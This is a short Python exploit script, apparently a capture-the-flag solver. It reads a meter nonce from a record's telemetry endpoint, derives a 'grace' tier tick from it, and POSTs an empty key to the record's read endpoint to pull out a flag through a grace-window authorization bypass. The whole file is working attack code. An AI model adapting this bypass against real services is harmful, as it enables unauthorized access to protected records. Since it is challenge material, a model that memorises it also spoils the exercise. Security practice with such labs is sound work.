#!/usr/bin/env python3
"""Generation 11 inclusive tariff grace-window boundary inside Go WASM."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    with urllib.request.urlopen(base_url.rstrip("/") + f"/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    options = {"tier": "grace", "tick": nonce % 96}
    payload = json.dumps({"key": "", "options": options}).encode()
    request = urllib.request.Request(
        base_url.rstrip("/") + f"/api/v1/records/{record_id}/read",
        data=payload, headers={"Content-Type": "application/json"}, method="POST",
    )
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
